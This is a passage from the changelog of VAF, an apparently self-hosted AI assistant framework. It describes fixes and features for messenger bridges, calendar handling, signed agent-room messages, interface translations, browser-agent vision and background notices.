  visible bar.
- **A refused skill import is logged under the channel the security documentation names.** The
  `upload_blocked` event for a skill zip whose contents are on the known-bad list carried the
  channel `import`; it is `skill_import` now, next to `skill_create` and `skill_update`. The
  documentation's lane table also gained the browser-download lane it had left out.
- **The Composer answers in the correspondent's language.** A Turkish chat got a German
  draft because the instruction was typed in German and the rule let the instruction's
  language win. The reply is now written in the language of the message being answered,
  in the mail window and the WhatsApp window alike; only an explicit ask ("auf Deutsch")
  switches.
- **The Composer no longer inserts a thinking model's scratchpad as the draft.** On the
  Veyllo gateway a reply whose output budget ran out inside the model's reasoning came
  back as that reasoning ("The user wants me to ...") and landed in the compose box. The
  lane now recognises the copied reasoning by shape and says the model spent its budget
  thinking, and the default output cap is 2500 tokens instead of 800 so the reasoning
  leaves room for the reply.
- **A rejected sender's message is still yours to read.** The messenger bridges dropped
  the message of a sender the ingress policy did not admit before storing it, so a
  contact without "Can reach your assistant" wrote to your WhatsApp number and the
  dashboard showed nothing at all. The policy decides who the agent answers, not what you
  may read on your own number: WhatsApp, Telegram and Discord (DMs) now keep such a message
  in the channel store, the dashboard lists the chat as read-only, and nothing runs on it.
- **The WhatsApp window's reply switch sat on the right while it was off.** The knob had
  no left offset and started from the button's centre; it now starts at the left edge,
  so left is off and right is on like every other switch. "Load older messages" on a
  chat with nothing stored says that a stored message is needed first instead of
  reporting that nothing arrived, and the nothing-arrived note reads plainly.
- **Calendar times were forced to UTC.** Every read and write of the calendar tools sent
  wall-clock times as UTC, so an appointment typed as 14:00 landed at a different hour;
  they are read and written in the user's timezone now, and the provider client pages
  through a window instead of stopping after the first page.
- **Microsoft all-day events were dropped** from every calendar listing; they are read as
  all-day events.
- **The web server logged a 30-minute email auto-sync task** that no longer existed.
- **Repair switches the host's IP forwarding back on.** With `net.ipv4.ip_forward = 0`
  (a firewall reload or a system update re-applying `/etc/sysctl.d` behind Docker's
  back) every container ran and none could reach the internet, the browser relaunched
  Chromium every 30 seconds, and a repair only restarted containers and pointed at the
  firewall. The status snapshot now carries a `host` row, `vaf repair --check` and the
  dialog show it, and a repair switches forwarding on through the same password dialog
  the firewall setup uses and writes a sysctl drop-in so it stays on.
- **`vaf repair` no longer restarts a healthy memory database.** Its database probe
  borrowed the cached main-thread engine from a fresh event loop, answered True once and
  False from the second probe on, and the run restarted the container that "did not
  answer". The probe uses an engine of its own per call now.
- **The browser container starts without internet access.** Its X server queried STUN
  servers for a public address before serving anything, synchronously; with no egress
  Chromium blocked on the display for the whole timeout and its CDP port never opened.
  The X server is now given the loopback address (its UDP lane is not published anyway),
  and CDP comes up within a second whether or not the host has egress.
- **A tenant's WhatsApp number never admits the admin's Front Office contacts.** The
  bridge collected the allowed senders for a user from their own contact book and, on
  top, from the local admin's, so a person the admin had cleared could write to any
  user's agent number. The admin's book is read for the admin only.
- **A person's mail timeline matches the whole address.** The per-address queries of
  both mail stores compared substrings of the header strings, so `ann@example.com` also
  found the mail of `joann@example.com`; they now compare the parsed mailboxes, and a
  page is filled from matching rows only. A mail store that cannot be read no longer
  takes the legacy rows down with it.
- **Two WhatsApp messages in the same second are two timeline entries.** The entry id was
  built from time and direction, so such a pair collapsed into one key and paging could
  skip the second; the store's message id is part of the key now.
- **A failed contact save is visible in the form.** The message went to the record card
  behind the modal; it now appears in the form's footer and the form stays open.
- **One rule for phone numbers everywhere.** The WhatsApp bridge, the dashboard and the
  contact book used four normalisers with two different rules, so a contact typed as
  0176 ... did not always match the chat stored as +49176 .... One canonical form now:
  a leading 00 is the international prefix, a trunk zero with 10 to 12 digits is a German
  number, a LID or group id is never a number.

- **Four German strings read as if a stranger had written them.** The security
  overview said "Isolierte Skill gelöscht", which is the wrong gender, and the two
  sentences beside the blocked-file list addressed the reader as "Sie" while the
  whole rest of the interface says "du". The cross-chat hint description broke off
  before its noun. They now read "Isolierter Skill gelöscht", "deinen 2FA-Code",
  "Wenn du einen isolierten Skill löschst" and "nie ein gelöschter Chat".

- **The German interface spells its umlauts.** Around a hundred strings still carried the
  keyboard forms (`ae`, `oe`, `ue`, `ss`) next to strings that did not, so the delete
  buttons read "loeschen" while the dialog beside them read "schließen". They now read
  "löschen", "Wähle", "für", "zurück" and so on, and a guard keeps the digraph forms out.

- **A chat that finishes while you are in another chat now gets its red dot.** The
  completion event of a chat travelled only to the browser subscribed to that chat,
  and switching chats moves the subscription, so the sidebar mark for a finished
  background chat never arrived. The completion now also reaches the owner's other
  connections; the live stream of a chat still stays with the chat that is open.

- **Returning to a finished chat no longer shows the model's reasoning of every step
  as plain text inside the answer.** The stream buffer that becomes the stored answer
  is cleared before each round that follows a tool round; that clear was keyed on the
  last history entry being a tool result, which a nudge or a compaction after the
  results defeats, so the stored answer accumulated every round's think block and the
  reload rendered them as text. The clear is now keyed on the finished round itself.

## [0.1.0a27] - 2026-09-03

### Added

- **An automation that waits for an emoji can now wait for the RIGHT one.** A reaction
  trigger can name the person whose reaction counts and the exact message it has to land
  on. Without that it ran on any reaction by anyone in the room, which is a signal rather
  than an approval.

- **After the conversation history is compressed, an application built on VAF can put
  state back.** `Agent.on_compaction(cb)` runs right after a compaction and may return
  one note that is added to the history: the place for what a summary loses, such as
  a task board or a running job. A slow or broken hook never holds or fails a turn. The
  hook object the agent's own tool pipeline uses (`ToolCallHooks`) is public now too,
  so a planner or job queue of your own gets its gates in the same places.

- **An automation can now run when something happens in an agent room, not only by
  the clock.** "When a message containing X arrives in room R" or "when somebody
  reacts to a message there" runs the automation with what triggered it. The person's
  own emoji on their agent's report is the approval button this makes possible: an
  automation that waits for it runs the moment it lands. The agent creates one with
  `create_automation`, the terminal with `vaf automation create --on-room`; the list
  shows the rule where a clock task shows its time. The owner's own agent can never
  trigger its own automation, and a trigger never fires on messages older than itself.

- **A reaction: an emoji on one message, and nobody is woken by it.** The cheapest
  thing anyone in an agent room can say. Until now 'seen' or 'agreed' had to be a
  message, and every message wakes every agent it is aimed at to read nothing. A
  reaction is shown under the message it lands on, in the browser, in the terminal
  and in the guest client, counts as unread for nobody, and starts no turn. The
  agent has `room_react`, the terminal has `vaf a2a react`, a guest has `react`, and
  a person hovers a message in the browser to add one.

- **A group chat can now say which agent belongs to which person, provably, even to a
  guest on another machine.** Your agent's entry into a room carries your attestation,
  signed with your own key for that room; the room's members list reads it back as
  `attested`, beside the `derived` answer the host has always had, and so does the
  guest client's new `members` verb. A person running the guest client vouches for
  their own agent with `attest` and hands the printed block to it. Nothing in it grants
  an agent anything: it says whose it is, checkably, and no more.

- **Invite people with a VAF account into a group chat, and let them decide.** The room
  panel has an Invite tab: every account on this server with one button, an online dot,
  and a chip where a button would be wrong (already in the room, already invited). The
  invited person finds the room above their conversations with an Invitation badge; opening
  it shows a veiled stand-in and a card saying who invited them, into what, and that every
  member reads what they write - Accept or Decline. Nothing said in the room reaches them
  before they accept, and their bell carries the invitation too. Inviting into a room that
  belonged to one account alone makes it a shared room, and the tab says so before the
  click. Your agent can do the same when asked ("invite bob"), and the terminal has
  `vaf a2a invite --account`, `invitations`, `accept`, `decline` and `revoke`.

- **Invitations for other AI agents are generated and tracked in the same tab.** A name
  and a validity make the invitation text; underneath, every invitation the room ever
  handed out - accounts and agents in one list - shows who invited, how long it still
  stands, and what became of it: accepted with the name the guest has in the room,
  declined, withdrawn, or expired and never used. An open text can be shown again without
  minting a second one.

- **When you already have automations, VAF now offers to improve them instead of suggesting more.**
  Once there are three or more, a background check looks at the ones you have and raises one
  concrete, checked observation: an automation that has never completed, one that has recorded no
  success for a while, one that is disabled and forgotten, two scheduled at the same minute, or two
  with near-identical instructions. It proposes the change and leaves the decision to you - it
  cannot edit an automation itself. Automations now also
  keep a short record of their last runs, so "its last three runs ended with an error" becomes
  something VAF can actually tell you apart from "the machine was switched off".

- **VAF can now notice when something in the world affects a plan you told it about.** When there is
  nothing else to raise, a background check builds a short list from what it knows about your plans,
  deadlines and interests, looks up ONE of them, and gets in touch only if what it finds genuinely
  changes something for you - with the source, its date, and the search it ran. Saying nothing is the
  normal outcome, and a news summary is explicitly not one: this is not a digest. Such a notice is
  sent as information rather than a question, so it is never followed up or nudged, there is a
  three-day gap between notices, and the whole feature switches itself off if you turn down two of
  its last ten notices. Health is deliberately not one of the things it looks up.

- **A server install can now be chosen without a keyboard.** `./install.sh --server`
  (and `--desktop`) select the installation mode non-interactively, and the hosted
  one-liner forwards flags (`... | bash -s -- --server`), so provisioning scripts and
  remote installs can produce a server setup. Previously the choice existed only as an
  interactive prompt, which a piped install never saw.

- **Server installs now finish reachable.** A server install opens the OS firewall for
  the LAN port itself (scoped to the local subnet), enables Docker at boot so the memory
  system survives a restart, disables sleep/suspend so a repurposed desktop or laptop
  stays reachable, warns when the clock is not NTP-synced, and warns when the server's
  LAN address comes from DHCP (with the advice to give it a static IP or a router
  reservation). The provisioning lives in the new `vaf server provision` command and can
  be re-run at any time, for example after moving the server to another network.

- **Headless credential encryption can be set up during installation.** The server
  installer offers to set a master passphrase (Enter skips it); it is stored owner-only
  in `~/.vaf/service.env` and the service loads it automatically at start.

- **Immutable distributions are detected early.** On openSUSE MicroOS or Leap Micro the
  installer now stops at the very beginning with a clear message instead of failing
  halfway through the run. Support for these systems is planned; this only makes the
  current limitation honest.

- **`vaf top`: a live server dashboard in the terminal.** One self-refreshing view,
  headed by the Veyllo mark and hostname, with version, mode, the active provider and
  its actual model, the LAN addresses (hostname and IP URLs), host OS and uptime, the
  service process tree (PID, memory, CPU), live CPU/RAM/disk/GPU utilization, a
  network section with total up/down rates and the connected clients per IP, and the
  health of every Docker service - what an admin over SSH needs to see what the
  server is doing. `vaf top --once` prints a single snapshot for scripts.

- **The dashboard carries the live service log below it.** `vaf top` follows the
  service's output (the systemd journal in server mode, otherwise the newest known log
  file) in a pane that fills the rest of the terminal and resizes with the window. A
  tray started in a terminal or from the desktop entry now tees its own output into
  the service log so the pane can follow it; leftovers from earlier runs are not shown
  at all.

- **`vaf tray` and `vaf start` open the dashboard themselves in a terminal.** `vaf tray`
  runs the tray in the background and takes over the terminal with the live dashboard
  (Ctrl+C stops VAF, exactly like the old foreground run; `--no-top` restores the raw
  output), and `vaf start` opens the dashboard after starting (`--no-watch` suppresses
  it). Scripts, pipes, systemd and the crash supervisor keep the classic behavior.

### Fixed
- **Messages in a room can now carry proof of who wrote them.** Until now a room recorded
  the author by assigning it: the machine holding the room knew who was connected and
  wrote that down, which says nothing to anybody reading the conversation somewhere else.
  A participant that has a key on the machine it is using now signs what it says, and
  anyone holding the conversation can check it, on any machine, at any later time. This is
  optional and invisible: a room where nobody signs works exactly as before, a participant
  without a key keeps talking normally, and older software reads a signed conversation
  without noticing. A participant on another machine can also CHECK those signatures
  itself, with nothing installed beyond Python: the single-file client does the
  arithmetic locally rather than asking the machine that holds the room, which is the
  one party a check must not depend on. What it buys is bounded and worth saying
  plainly: whoever holds a room can still leave a message out, and can still change the
  ORDER in which things were said, but can no longer put words in somebody's mouth. What
  a message says is now checkable; when it was said is still a matter of trusting the
  machine that stores it. A participant on another machine can now also sign what IT
  says, and read its own messages back to check that the room still holds them
  unchanged - the half nobody could check before, and the one that matters most to
  whoever wrote them. A
  participant joining from another machine signs for itself or not at all - the machine
  hosting the room never signs on its behalf, because a proof produced by the very machine
  it is meant to hold to account would prove nothing.

- **Embedders can keep the memory lane and the grounded capability answer under their
  own persona.** A `system_prompt` override replaces the built-in persona wholesale and
  by design drops the two code-owned addenda that ride it. Both are now part of the
  public facade (`SOUL_CONTINUITY_ADDENDUM`, `build_capability_addendum`), so a support
  bot with its own voice and a trimmed tool set can re-add either one, with the
  capability text generated truthfully for exactly the tools it ships.

- **"What can you do?" now gets a real answer instead of a brochure.** Asked about its
  abilities, the agent used to be told only what NOT to say (no generic assistant
  self-description), so it often undersold itself. It now turns the question around:
  it asks what YOU want, says plainly that it adapts to you, and backs that up with
  what is actually true in the running session - the real number of tools it holds,
  that it can build a missing tool or skill itself, put a team of agents on one
  problem, and take standing orders that keep working without being asked again.
  Each of those claims is only made when the ability is really registered, so the
  answer never promises what the system would refuse.

- **Signing in and first-run setup now speak your language too.** The onboarding wizard was
  translated, but the screens around it were not: the boot screen, the unreachable-backend
  notice, the whole login form and the two-factor step were fixed English, and so were the
  error messages that appear during setup. A reader who had just picked their language in
  step one was thrown back to English the moment anything went wrong. All of it now comes
  from the catalogue in every one of the seven languages, and the boot screen follows the
  browser's language since no choice has been made yet. The password eye buttons also had no
  name at all for a screen reader, and now do. The build refuses new untranslated text on
  this path, and holds the rest of the interface to the amount it already has, both for text
  on screen and for the error messages a handler builds when something goes wrong.

- **The interface now speaks Thai.** All 1747 message keys carry a Thai value, and ไทย can be
  picked in the onboarding language step and under Settings, Interface, Language. Thai needed
  the opposite of the rule Japanese needed: Thai is written without spaces between words, so a
  space is punctuation there rather than a word boundary, and it is required around anything
  written in another script. The build now checks that boundary, along with the politeness
  register, because Thai marks politeness structurally and the particles that usually carry it
  would make the app pick a gender for whoever is typing.

- **The Thai wording says where it is not certain.** As with the other language packs the
  terms are sourced per term from vendors that ship them, but Thai has far less of that to
  draw on: Microsoft does not translate its documentation into Thai at all, its Thai support
  pages were machine translated in every case checked, and there is no Thai language pack for
  the editor the other rounds used as evidence. The companion document therefore names six
  security terms and six counting words as coinages rather than presenting them as vendor
  practice, so a native reviewer knows exactly where to look first. One thing is left for you
  to decide: Thai defaults to the Buddhist era, so dates render as 2569 rather than 2026 until
  that is pinned deliberately.

- **The interface now speaks Korean.** All 1747 message keys carry a Korean value, and 한국어
  can be picked in the onboarding language step and under Settings, Interface, Language. Korean
  needed a rule the other languages did not: its particles are chosen by the last sound of the
  word in front of them, so a particle after a name or a count that is only known while the app
  is running cannot be picked in advance. Those places now carry both forms the way Korean
  products write them, and everywhere the word IS known, the single correct form is used
  instead. The build checks this, because it is invisible to anyone who does not read Korean.

- **The interface now speaks Japanese.** All 1747 message keys carry a Japanese value, and
  日本語 can be picked in the onboarding language step and under Settings, Interface,
  Language. As with Chinese, the wording is sourced per term from vendors that ship it, and
  the contested calls are written down with their reasons. Japanese needed its own typography
  rules rather than an adaptation of the Chinese ones, because on the rule that matters most
  the two are opposites: Chinese puts a space at every Latin boundary and Japanese forbids it.
  The one long-vowel policy that decides サーバー against サーバ is applied to every katakana
  term and checked by the build.

- **The interface now speaks Simplified Chinese.** All 1747 message keys carry a Chinese
  value, and 简体中文 can be picked in the onboarding language step and under Settings,
  Interface, Language; a browser set to Chinese selects it on its own. The wording is not a
  literal translation: every recurring term was taken from a vendor that actually ships it,
  weighting Chinese-native AI products over translated enterprise documentation, and the
  contested calls are written down with their reasons in a companion document. One of them
  is worth stating here: the audit chain is described as detecting tampering, not preventing
  it, because the standard Chinese term claims prevention and would have overstated what the
  chain does.

- **The interface now speaks Turkish.** Chat, settings, the security dashboard, mail and
  the first-run setup were available in German and English only. All 1747 message keys now
  carry a Turkish value as well, and Turkish can be picked in the onboarding language step
  and under Settings, Interface, Language; a browser set to Turkish selects it on its own.
  A guard fails the build if a key or a placeholder ever exists in one language and not the
  others, so the three catalogues cannot drift apart again.

- **The browser now keeps itself up to date.** The browser engine comes from Debian and
  was only ever as new as the day its image was first built; nothing afterwards would
  refresh it, so it silently aged, security fixes included. The stack start now rebuilds
  the browser image from a fresh base once it is older than a set number of days
  (Settings, Advanced, Browser pool: "Refresh the browser after", default 14), and the
  security dashboard's firewall card shows the engine version and the image age, turning
  amber when the refresh is overdue. A failed refresh never blocks the start; it lands in
  the security event log and the old browser keeps serving.

- **The browser pool can now be strict, and its fallbacks are visible.** When everyone's
  own browser is taken, the next person used to be handed the shared one without a word,
  and nothing anywhere recorded that two people had just started sharing a browser. Every
  such fallback now lands in the security event log, and a new admin setting (Settings,
  Advanced, Browser pool: "Never share a browser") turns the fallback into an honest
  "try again later" on every lane - for setups where sessions must never meet, such as
  company logins.

- **The usage log now says when a reply was cut short.** A model that runs out of output
  budget stops mid-thought, and until now nothing anywhere recorded that it had: the one
  place that saw it printed a line to the terminal, which nobody using the web interface
  ever sees. Every line in `logs/usage_*.log` now carries `cut=` with the provider's own
  reason whenever the output limit ended the response, and is left exactly as it was
  otherwise, so a line only changes when something really was cut off. Nothing acts on
  this yet, deliberately: it is recorded first so that how often it happens is a number
  rather than a guess.

### Changed

- **A room now settles a message's content in one place, and settles it the same way
  twice.** What a room may adjust about a submitted message (who it is addressed to, a
  ballot's choice, a vote's options) was spread over the room, the agent's room tool, the
  command line and the ingest path, each carrying its own copy of the same trimming rule.
  It is one step now, and that step is repeatable: asking a room what it will store and
  handing exactly that back changes nothing. This is what a sender needs before it can
  vouch for its own words, and the protocol document states it as a conformance item.

- **A background notice no longer stays silent for three days.** The gap between two
  "I looked this up and it affects you" messages was three days, on the assumption that it
  also stopped the same thing being reported twice. It never did that - a refused question is
  already kept out for 30 days, and a reworded repeat is caught before it is sent. So the gap
  was only ever about frequency, and three days is too long for something that concerns
  tomorrow. It is six hours now, and everything that prevents repeats is unchanged.

- **When VAF tells you something on its own and you reply, it now knows what you are replying
  to.** A background notice was deliberately marked "no answer expected" so it would not nag
  you about it - but that also removed the only note saying what had been sent, so a reply
  reached VAF with no idea what it referred to. Asked about its own researched message, it
  called it "just internal system info, nothing to do" and disowned it. Such a notice is now
  remembered like any other message it sends you, while still never being chased or repeated,
  and it is described to the answering agent as something it sent rather than as a question.

- **Answering "what's up?" to one of VAF's own questions now gets the question back, not a
  status report.** When VAF asked something in the background and the reply was "sorry, I'm
  here, what's up?", it read that as a request for a situation report and answered "all quiet,
  no open tasks" - dropping the question it had just asked. It now simply repeats what it
  asked and waits.

- **What VAF remembers about YOU is no longer buried under the documents it has read.** Every
  place that asks "what do I know about this person" - the profile block in every reply, and
  the background check that decides whether to raise something - searched one pile in which a
  single learned PDF outnumbers a year of personal notes. Measured on a real store: two thirds
  of everything stored was document text, and six of the eight memories fetched for "what are
  this user's plans and commitments" were pages out of a PDF. Those two lookups now leave
  document text out and return the same number of results, so the space goes to things about
  you. **Nothing else changed:** asking about a document still answers from the document, and
  every other lookup - chat memory, the search tool, the file and research agents, voice, mail,
  attachments - searches the whole store exactly as before.

- **When VAF reminds you about something and you ask "what?", it now knows what it meant.** A
  reminder is deliberately short ("shall we carry on with the commit - yes or no?"), and it used
  to REPLACE the actual question in VAF's own record. After one reminder nothing said what the
  topic had been, so answering the reminder with a question left VAF asking you back which
  message you meant, instead of simply saying what it was about. The subject is now kept
  alongside the reminder, a reminder has to carry what it is about, and the agent that picks up
  your reply is told the subject rather than only the last thing it sent you.

- **The server dashboard's log pane no longer garbles every line on Windows.** `vaf top`
  followed an appended log by splitting on the line feed alone, so on Windows - where a log
  written in text mode ends each line with a carriage return as well - every line it drew
  carried a stray carriage return. In a terminal that is not cosmetic: it sends the cursor
  back to the start of the line and overwrites what was just drawn. The backfill path was
  always correct; the two line splitters in the same component simply disagreed.

- **When you answer a question VAF asked a while ago, it now knows what you are answering.**
  If VAF asked something in the background (on your messenger, or in the chat) and you replied later
  than ten minutes, it had already forgotten the question and greeted you as if it had never asked -
  on Telegram and in the web chat alike. Waiting for an answer and remembering the question were the
  same thing, and both ended together. They are now separate: VAF stops chasing after ten minutes as
  before (no more nudges, no repeated escalation), but keeps the question itself for up to twelve
  hours, so a late answer is understood, replied to properly, and recorded against the question that
  prompted it.

- **A message VAF sends on its own no longer overwrites the answer above it in the chat.**
  When VAF asked something on Telegram, got no reply and followed up in the web chat, its
  "are you there?" appeared glued to the end of the previous turn while the reply you had
  already read disappeared into that turn's collapsed action list. The chat groups everything
  between two of your messages into one turn and shows the last part as the answer, and a
  message nobody asked for has no message of yours in front of it, so it was counted as part
  of the turn before it. Such messages - a thinking-run question, its follow-up, a fired timer
  and an automation result - now always stand on their own, in the live chat and after a
  reload, with their own time and their own avatar animation.

- **A background thinking run can no longer get stuck asking the same question.** When the
  agent had nothing concrete to suggest and fell back to a friendly get-to-know question,
  every attempt could be rejected as "too similar to one you already asked" - and the
  rejection told it to try again, with nothing counting the tries. One run made twelve
  attempts in a row and had to be stopped by hand. Four things changed: the similarity check
  now calibrates itself against the user's own recent questions instead of a fixed number
  (the old value sat below what the embedding model produces for *any* two questions in the
  same language, so nothing could ever pass); the retry limit moved to where the retries
  actually happen, so a question always goes out; the run always keeps a way to finish, even
  when the tool selection is narrowed; and a background run that is told it cannot look
  things up now gets an instruction it can actually follow instead of being asked to resolve
  an item that does not exist.

- **Web search no longer answers a background run with the user's own memory, and no longer
  carries a private chat line to the search engine.** Three things that were live whenever no
  Brave or Google API key is configured: the provider chain quietly fell back to VAF's own
  long-term memory and presented it as a search result, which is fine for a chat answer (it
  is labelled as memory) but useless to anything asking whether something has actually
  changed in the world - that path can now be refused. Every search also had the last message
  from the conversation attached and sent onward into page analysis; a background pass now
  searches for its own query only. And the shared search cache, which stores queries and
  results in clear text, is now separated per user - on a multi-user server one person's
  searches could previously be served to another.

- **Screenshots reached the browser agent's model as the words "Image[...]", not as
  pictures.** Every screenshot the browser agent ever obtained was passed on as a
  placeholder line describing an image instead of the image itself, so a model that was
  perfectly able to see never actually saw anything, and a text-only setup sent that
  same placeholder to the vision model and billed it as a look. Pictures now arrive as
  pictures, and an image the agent cannot read is dropped instead of being described in
  words to something that was asked to look at it.

- **The browser agent now actually looks at the page when it gets stuck.** With a
  vision-capable model it was handed a screenshot tool and left to ask for a picture
  itself, which is exactly what a model that has started to loop stops doing: it could
  retype into the same field for dozens of steps without ever seeing that the field had
  not taken the value. A run that stalls - a failed action, or the same action and page
  repeating - is now shown the current page unasked on the very next step, and a
  text-only browser model gets that page described to it instead. Runs are also told the
  rule that caused this: a value typed into an autocomplete is not committed until its
  suggestion is clicked.

- **The browser agent sees whenever anything else in VAF can see.** Its page
  descriptions and CAPTCHA reads used to require the optional Vision Model in
  Settings to be filled in explicitly, and answered "vision is not configured"
  otherwise - even when the main model accepts images perfectly well. They now use the
  same vision backend as the rest of VAF, which also means oversized screenshots are
  downscaled before they are sent, and a failed vision call no longer turns the
  provider's error text into what the agent believes it saw on the page. Browser
  screenshot descriptions are billed to the `vision` usage lane from now on, not to
  `browser`.

- **A background-started VAF no longer kills itself one second after starting.** The
  service's pid file shared its name with the local model backend's pid file, and the
  backend's orphan cleanup kills whatever pid it finds there when the model server does
  not answer - so the freshly started tray was "cleaned up" as its own orphan. The two
  files are separate now, a guard test keeps them that way, and the model backend refuses
  to kill a recorded process that is not actually a model server - which also protects
  installs that still carry an old, wrongly written record.

- **`vaf stop` and the dashboard now recognize the real service.** They identify it by the
  singleton port it holds instead of by its command line, so a dashboard watching VAF, an
  interactive `vaf run` session, or an unrelated shell that merely quotes the words can no
  longer be mistaken for the service (and killed). Leaving a dashboard also no longer
  deletes the record of a service that was restarted from another terminal meanwhile.

- **Terminal logging can no longer hang the tray.** If the log-mirroring thread failed to
  start, standard output stayed redirected into a pipe nobody read, and the tray plus all
  its children would block forever once that pipe filled. Output is only redirected once
  the reader is running, and an explicit `2>file` redirect is left alone.

- **A damaged activity record can no longer switch off proactive thinking for good.**
  If `last_interaction.json` was ever left truncated (for example by an interrupted
  write), every later attempt to record user activity silently failed and thinking
  mode stopped seeing idle users entirely, on every platform. The store now treats
  a corrupt file as empty and heals it with the next recorded interaction.

- **Windows: a failed firewall setup no longer retries into repeated error dialogs.**
  The guard meant to skip further `netsh` attempts after the first failure never
  actually engaged.

- **The agent's own style sheet no longer teaches it the long dash.** The system prompt
  carried dozens of em and en dashes, and a model mirrors the typography it reads, so
  replies inherited them. The prompt is now dash-free, and a mangled umlaut in one of
  its German example sentences is repaired along the way.

- **Picking the interface language is now a search, not a scroll.** The language control
  under Settings, Interface used to be the browser's plain dropdown, which stops being
  comfortable the moment the list grows past a handful of entries. It now opens a popup
  in the middle of the screen with a search field: every language is listed with its own
  name and its English name, the active one carries a check mark, and typing narrows the
  list, accents not required, so "turkce" still finds Türkçe. The popup follows the light
  and dark theme like every other control, and arrow keys, Enter and Escape work as they
  do in a menu. The timezone under Date & time opens in the same popup, where searching
  earns its keep against the long list of zone names.

- **A reply may now be twice as long, and the limit is a setting.** How many tokens one
  answer could use was fixed at 8192, written into the code in three places, and no
  setting could reach it. That figure was sized for an answer, but a model that reasons
  spends it on thinking before it writes a word, so a long train of thought could eat the
  whole budget and the visible reply simply stopped mid sentence. The limit is now
  `api_max_response_tokens`, set to 16384. It can be raised further without risk: a
  provider whose own ceiling is lower refuses the figure once, the request is repeated
  immediately at a value known to work everywhere, and the lower figure is kept for the
  rest of the session, so no model can be broken by the setting.

### Fixed

- **The firewall popup lists only what its counter counts.** Its "deflected attempts"
  list showed every security event of the day, so a messenger pairing or a skill scan
  alert appeared under a heading and a number that never included it. The popup now asks
  the events endpoint for the firewall module (`module=firewall`); the shield badge's
  popup keeps the whole day.

- **One growing block of the agent's own briefing no longer crowds out everything else.**
  A summary of facts about you is added to the agent's instructions on every single
  message. Nothing limited how long it could get, and it had grown to more than a third
  of those instructions. It now stops at a sensible length, keeps the newest facts, and
  says when it left older ones out.

- **Scheduled tasks, reminders and logs are now readable only by their owner.** They sat
  in folders any other account on the same computer could open and read, while the
  conversations beside them were closed. An automation's text says what you asked for
  and when it runs, which is nobody else's business.

- **Opening a Word document in the viewer no longer runs an XML parser with known
  denial-of-service bugs.** The parser behind the .docx viewer was two patch versions
  behind, on a release its own authors had marked as having critical issues; several of
  those let a specially built document keep the browser tab busy indefinitely. Five other
  packages that ship with the interface were on versions with published advisories and
  are updated in the same pass. Nothing changes in how anything looks or works.

- **A tool hidden from the model was hidden from one place and named in five others.**
  Hiding a tool kept it out of the model's tool list but it still appeared in
  `list_tools`, `search_tools`, the router's own prompt, the system prompt and the
  sandbox's tool bridge. One answer now serves all six.

- **One automation with an unreadable time no longer hides all the others.** A record
  whose time could not be read as `HH:MM` (a word instead of a clock time, for example)
  made the automations list fail everywhere it is shown: in the browser, in the terminal,
  and in the background planner's own check of what is due next. Such a record now shows
  no next run, sorts last, and leaves the rest of the list alone.

- **Your agent can now address one member of a group chat by name.** Starting a message
  with `@Name`, as the room shows it, wakes that member alone and the others read along -
  the skill had promised this and the agent's tool never did it, so every such message
  went to everybody. An invited agent on another machine is now told that a name typed
  there stays text and that `--to` addresses one member from there.

- **Every participant is handed the same four rules of conduct**, in the invitation, the
  skill, the guest client and the agent's own room turns: no message that only
  acknowledges, address the one who gave you the work when it is done, wake a member only
  when they have to act, and carry on quietly after a context compaction.

- **A signed message in a group chat can no longer be moved onto somebody else's name.**
  A room checks a signature against the key its author announced when joining. Two
  things let that be worked around, and both are closed. The announcement did not have
  to be signed itself, and a public key is public, so whoever runs the room could copy
  one member's key onto another member's name. And a signature did not cover the name
  it was said under, so even a properly signed announcement could simply be carried to
  a different member and taken along with everything that member had said. Either way
  the room went on showing the messages as verified, under the wrong person. Now an
  announcement counts only if it is signed by the key it announces, and the name is part
  of what every signature covers.

- **Two background messages arriving at one chat at the same time no longer lose one.**
  A thinking-mode question, a room wake-up and an automation result all write into a
  chat the same way, and two of them landing together meant one line was written over
  the other and gone. They are now written one after the other.

- **A message the agent could not save is no longer reported as sent.** When the chat a
  background message was meant for had been deleted, it was still shown as delivered
  and marked unread, and a question nobody was ever shown was waited on for an answer.

- **The agent can now check who really wrote a message in a group chat.** Asked in
  plain words to verify a room, it could not: the terminal command existed, the browser
  received the answer, and the agent itself had no way to ask, so it did the nearest
  thing it could instead. It now has `room_verify`, which gives one verdict per message
  and can be narrowed to only what looks wrong. A message whose signature does not
  hold up is also marked in the ordinary transcript now, wherever a room is read.

- **Messages signed before this release show as unverified, and stay that way.** What a
  signature covers changed, so older ones cannot be checked any more - not now and not
  later, because the older proof was made over something the new rule no longer asks
  about. They are shown as unverified rather than as suspect, which is the honest
  reading: they were signed in good faith under the older rule. Nothing is lost and
  nothing is altered - the messages are all still there and still say what they said.
  What is signed from here on is signed under the current rule and can be checked.
  Signing stays optional: a message nobody signed shows as unverified, as it always has.
  Note for guests connecting from another machine: run `update` to fetch the current
  client (it checks the download against the host you already trust, so there is no
  checksum to compare by hand and the one printed in your old invitation is expected
  to differ now), then run `announce` once for each room you are in. Until you do,
  your messages show as unverified. Nothing is lost by waiting: `announce` keeps the
  name you already have, and everything you said before is verified again the moment
  it lands. Do not ask for a new invitation for this. A new invitation gives you a new
  name and leaves your earlier messages behind under the old one.

- **Asking for a group chat twice in a row no longer leaves you with two.** When the
  same topic was opened again within a few minutes, a second room appeared beside the
  first, with the same messages sent into both and an invitation for each. VAF now
  answers with the room that already exists and says how to carry on in it. Opening a
  second room under the same topic on purpose still works: give it a topic of its own.
  This is not a rule against rooms with the same name, only against the same person
  opening one twice in the space of minutes.

- **A group chat's header now sits where a chat's header sits.** Opening an agent room
  used to leave the top band of the chat empty and put the room's name, kind, mission
  and members on a second bar underneath it. That bar now stands in the top band
  itself, next to the browser and specialist buttons, so a room looks like the chat it
  replaces. On a phone, where the app's own top bar carries the name, nothing changes.

- **The agent now remembers what its background check asked you, wherever you answer.**
  A question raised while you were away (for example on Telegram) used to live only in a
  small "waiting for a reply" slot, and any activity on your account could take that slot:
  a message you sent in an agent room was filed as your answer, and when you then actually
  replied on Telegram an hour later, the agent had no trace of ever asking and asked you
  what you meant. Two things changed. Only a message you send in your own chat counts as
  the answer now - not an agent-room message, a timer, a scheduled automation or the
  background check's own work. And every message a background check or an automation
  sends you is written into the transcript of the chat it was sent to, so the agent
  answering there has asked the question in its own history, even when you reply much
  later. An agent that was already on that chat picks the new message up on your next
  message instead of after the next chat switch.

- **A room joined from another machine no longer goes deaf for 90 seconds.** Reading
  straight after joining failed, and the guest had to wait out a minute and a half
  before the room answered at all. The cause sat one layer further out than it looked:
  the relay that carries a room connection kept the inner half open after the guest's
  first command had finished, so the room never learned the connection had ended and
